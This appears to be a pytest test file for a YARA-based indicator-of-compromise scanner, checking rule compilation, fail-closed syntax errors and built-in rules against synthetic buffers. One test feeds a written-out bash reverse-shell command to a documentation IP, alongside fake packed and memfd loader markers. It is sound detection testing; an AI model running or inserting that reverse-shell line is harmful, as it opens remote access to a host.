from __future__ import annotations

from pathlib import Path

import pytest

from raksa_iocscan.builtin_rules import get_builtin_ruleset
from raksa_iocscan.yara_engine import (
    YaraSyntaxError,
    compile_rules_text,
    evaluate_yara,
    scan_bytes,
    verify_rules_path,
)


def test_yara_compiler_text_hex_regex_and_conditions(tmp_path) -> None:
    rule_src = """
// Single-line comment
import "pe"
rule Test_Complex_Rule : custom high {
    meta:
        author = "luminariadev"
        severity = "critical"
        description = "Detects synthetic PE header plus hex jump and regex token"
    strings:
        /* Multi-line
           comment */
        $txt = "RaksaMarker" nocase fullword
        $wide = "WideTag" wide
        $hex = { DE AD ?? EF [1-3] ( AA BB | CC DD ) }
        $rx = /beacon_[0-9]{2,4}_v1/i
    condition:
        uint16(0) == 0x5A4D and filesize < 1MB and ($txt or $wide) and 2 of ($hex, $rx)
}
"""
    rf = tmp_path / "test.yar"
    rf.write_text(rule_src, encoding="utf-8")
    summary = verify_rules_path(rf)
    assert summary["valid"] is True
    assert summary["total_rules"] == 1

    compiled = compile_rules_text(rule_src)
    good_buf = (
        b"MZ\x00\x00 "
        + b"RAKSAMARKER "
        + b"\xde\xad\x99\xef\x11\x22\xcc\xdd "
        + b"BEACON_42_V1"
    )
    hits = evaluate_yara(compiled, good_buf, target_uri="file://synthetic.exe")
    assert len(hits) == 1
    assert hits[0].rule_id == "IOC-101"
    assert hits[0].evidence["yara_rule"] == "Test_Complex_Rule"

    # Fullword mismatch check: "RaksaMarkerX" must NOT match $txt fullword
    miss_buf = b"MZ\x00\x00 RaksaMarkerX \xde\xad\x99\xef\x11\xcc\xdd beacon_42_v1"
    assert scan_bytes(compiled, miss_buf) == []

    # Wide UTF-16LE match should still trigger
    wide_buf = (
        b"MZ\x00\x00 "
        + "WideTag".encode("utf-16le")
        + b" \xde\xad\x00\xef\x01\xaa\xbb beacon_99_v1"
    )
    assert len(scan_bytes(compiled, wide_buf)) == 1


def test_yara_syntax_error_fails_closed() -> None:
    with pytest.raises(YaraSyntaxError):
        compile_rules_text('rule Broken { strings: $a = "x" condition: $missing }')
    with pytest.raises(YaraSyntaxError):
        compile_rules_text('rule Unclosed { strings: $a = { AA B } condition: $a }')


def test_builtin_rules_match_synthetic_and_zero_fp_on_own_source() -> None:
    builtin = get_builtin_ruleset()
    assert builtin.total_rules == 6

    elf_upx = b"\x7fELF" + b"\x00" * 16 + b"UPX0\x00UPX1\x00UPX!\x00"
    upx_hits = evaluate_yara(builtin, elf_upx, target_uri="file://packed.elf")
    assert [h.rule_id for h in upx_hits] == ["IOC-103"]

    elf_memfd = b"\x7fELF" + b"\x00" * 16 + b"memfd_create\x00/proc/self/fd/\x00"
    memfd_hits = evaluate_yara(builtin, elf_memfd, target_uri="file://loader.elf")
    assert [h.rule_id for h in memfd_hits] == ["IOC-102"]

    shell_hits = evaluate_yara(
        builtin,
        b"#!/bin/sh\n" + b"bash -i >& " + b"/dev/" + b"tcp/198.51.100.1/4444 0>&1\n",
        target_uri="file://rev.sh",
    )
    assert [h.rule_id for h in shell_hits] == ["IOC-101"]
    assert scan_bytes(builtin, b"async func sync helper\n") == []

    src_root = Path(__file__).resolve().parent.parent / "src" / "raksa_iocscan"
    for py_file in sorted(src_root.glob("*.py")):
        data = py_file.read_bytes()
        assert scan_bytes(builtin, data) == [], f"Unexpected built-in YARA match in {py_file.name}"
